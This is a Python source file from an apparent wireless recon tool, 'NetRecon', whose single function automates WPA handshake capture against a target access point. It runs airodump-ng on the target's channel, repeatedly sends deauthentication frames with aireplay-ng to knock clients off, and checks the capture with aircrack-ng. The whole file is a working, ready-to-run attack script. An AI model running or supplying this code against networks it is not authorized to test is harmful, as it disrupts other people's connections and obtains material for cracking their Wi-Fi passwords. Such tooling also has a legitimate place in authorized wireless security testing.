"""
NetRecon — Handshake Capture
Orchestrate WPA handshake capture using airodump-ng with optional deauth trigger.
"""

import subprocess
import os
import signal
import time
import tempfile
from netrecon.utils.console import (
    console, print_success, print_error, print_info, print_warning
)


def capture_handshake(
    interface: str,
    ap_bssid: str,
    channel: int,
    output_file: str | None = None,
    timeout: int = 60,
    deauth: bool = True,
    deauth_count: int = 5,
) -> str | None:
    """Capture a WPA handshake from a target access point.

    This orchestrates:
    1. Set channel on monitor interface
    2. Start airodump-ng to capture packets
    3. Optionally send deauth to force re-authentication
    4. Wait for handshake or timeout

    Args:
        interface: Monitor mode interface
        ap_bssid: Target AP BSSID
        channel: AP channel
        output_file: Output file path (without extension)
        timeout: Max capture time in seconds
        deauth: Whether to send deauth to trigger handshake
        deauth_count: Number of deauth frames

    Returns:
        Path to capture file (.cap) or None on failure
    """
    if output_file is None:
        output_file = os.path.join("output", f"handshake_{ap_bssid.replace(':', '')}")

    # Ensure output dir exists
    os.makedirs(os.path.dirname(output_file) if os.path.dirname(output_file) else "output", exist_ok=True)

    print_info(f"Target AP:    {ap_bssid}")
    print_info(f"Channel:      {channel}")
    print_info(f"Output:       {output_file}")
    print_info(f"Timeout:      {timeout}s")
    print_info(f"Auto-deauth:  {'Yes' if deauth else 'No'}")

    # Set channel
    subprocess.run(
        ["iw", "dev", interface, "set", "channel", str(channel)],
        capture_output=True, text=True, timeout=5
    )

    # Start airodump-ng capture
    print_info("Starting handshake capture...")
    airodump_proc = subprocess.Popen(
        [
            "airodump-ng",
            "--bssid", ap_bssid,
            "--channel", str(channel),
            "--write", output_file,
            "--output-format", "cap",
            interface,
        ],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
    )

    # Wait a moment for airodump to start
    time.sleep(3)

    # Send deauth to trigger handshake
    if deauth:
        print_info(f"Sending {deauth_count} deauth frames to trigger handshake...")
        deauth_proc = subprocess.Popen(
            [
                "aireplay-ng",
                "--deauth", str(deauth_count),
                "-a", ap_bssid,
                interface,
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        deauth_proc.wait(timeout=30)

    # Wait for handshake
    console.print(f"[muted]  Waiting for handshake (max {timeout}s)... Ctrl+C to stop[/muted]")
    handshake_found = False
    start_time = time.time()

    try:
        while time.time() - start_time < timeout:
            # Check if airodump captured a handshake
            cap_file = f"{output_file}-01.cap"
            if os.path.exists(cap_file):
                # Use aircrack-ng to verify handshake
                check = subprocess.run(
                    ["aircrack-ng", cap_file],
                    capture_output=True, text=True, timeout=10
                )
                if "1 handshake" in check.stdout.lower() or "handshake" in check.stdout.lower():
                    handshake_found = True
                    break

            time.sleep(2)

            # Send additional deauths periodically
            if deauth and (time.time() - start_time) % 15 < 2:
                subprocess.Popen(
                    ["aireplay-ng", "--deauth", "3", "-a", ap_bssid, interface],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                )

    except KeyboardInterrupt:
        print_warning("\nCapture interrupted by user.")

    # Stop airodump
    airodump_proc.send_signal(signal.SIGINT)
    try:
        airodump_proc.wait(timeout=5)
    except subprocess.TimeoutExpired:
        airodump_proc.kill()

    cap_file = f"{output_file}-01.cap"
    if handshake_found and os.path.exists(cap_file):
        print_success(f"Handshake captured! File: {cap_file}")
        return cap_file
    elif os.path.exists(cap_file):
        print_warning(f"Capture saved to {cap_file} but handshake not confirmed.")
        print_info("You can verify manually: aircrack-ng " + cap_file)
        return cap_file
    else:
        print_error("Handshake capture failed. No capture file created.")
        return None
